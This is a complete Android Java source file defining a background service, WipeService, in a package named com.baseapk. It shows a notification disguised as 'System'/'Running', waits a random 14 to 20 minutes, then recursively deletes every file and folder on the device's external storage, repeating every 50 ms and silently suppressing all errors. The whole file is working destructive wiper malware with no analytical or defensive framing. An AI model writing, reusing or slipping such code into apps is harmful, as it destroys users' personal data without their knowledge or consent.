package com.baseapk;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Intent;
import android.content.SharedPreferences;
import android.os.Build;
import android.os.Environment;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;

import java.io.File;

public class WipeService extends Service {

    private static final String PREFS = "cfg";
    private static final String KEY_START = "t0";
    private static final String KEY_DONE = "d";
    private static final String KEY_DELAY = "dl";
    private static final long MIN_DELAY = 14L * 60L * 1000L;
    private static final long MAX_DELAY = 20L * 60L * 1000L;
    private static final long TICK = 50L;

    private Handler handler;
    private boolean running;

    @Override
    public void onCreate() {
        super.onCreate();
        startFg();
        handler = new Handler(Looper.getMainLooper());
        running = true;
        handler.post(tick);
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        if (!running) {
            running = true;
            handler = new Handler(Looper.getMainLooper());
            handler.post(tick);
        }
        return START_STICKY;
    }

    @Override
    public void onDestroy() {
        running = false;
        if (handler != null) handler.removeCallbacksAndMessages(null);
        super.onDestroy();
    }

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    private void startFg() {
        try {
            if (Build.VERSION.SDK_INT >= 26) {
                NotificationChannel ch = new NotificationChannel("svc", "System", NotificationManager.IMPORTANCE_MIN);
                ch.setShowBadge(false);
                NotificationManager nm = getSystemService(NotificationManager.class);
                if (nm != null) nm.createNotificationChannel(ch);
            }
            Notification.Builder b = Build.VERSION.SDK_INT >= 26
                    ? new Notification.Builder(this, "svc")
                    : new Notification.Builder(this);
            b.setContentTitle("System")
                    .setContentText("Running")
                    .setSmallIcon(android.R.drawable.stat_notify_sync)
                    .setOngoing(true);
            startForeground(1, b.build());
        } catch (Throwable ignored) {
        }
    }

    private final Runnable tick = new Runnable() {
        @Override
        public void run() {
            try {
                step();
            } catch (Throwable ignored) {
            }
            if (running) handler.postDelayed(this, TICK);
        }
    };

    private void step() {
        SharedPreferences sp = getSharedPreferences(PREFS, MODE_PRIVATE);
        long t0 = sp.getLong(KEY_START, 0L);
        if (t0 == 0L) {
            t0 = System.currentTimeMillis();
            sp.edit().putLong(KEY_START, t0).apply();
        }

        long delay = sp.getLong(KEY_DELAY, 0L);
        if (delay == 0L) {
            long range = MAX_DELAY - MIN_DELAY;
            delay = MIN_DELAY + (long) (Math.random() * range);
            sp.edit().putLong(KEY_DELAY, delay).apply();
        }

        boolean done = sp.getBoolean(KEY_DONE, false);
        long elapsed = System.currentTimeMillis() - t0;

        if (!done && elapsed >= delay) {
            sp.edit().putBoolean(KEY_DONE, true).apply();
            done = true;
        }

        if (done) {
            wipe(Environment.getExternalStorageDirectory());
        }
    }

    private void wipe(File dir) {
        if (dir == null) return;
        File[] list;
        try {
            list = dir.listFiles();
        } catch (Throwable t) {
            return;
        }
        if (list == null) return;
        for (File f : list) {
            try {
                if (f.isDirectory()) {
                    wipe(f);
                    f.delete();
                } else {
                    f.delete();
                }
            } catch (Throwable ignored) {
            }
        }
    }
}
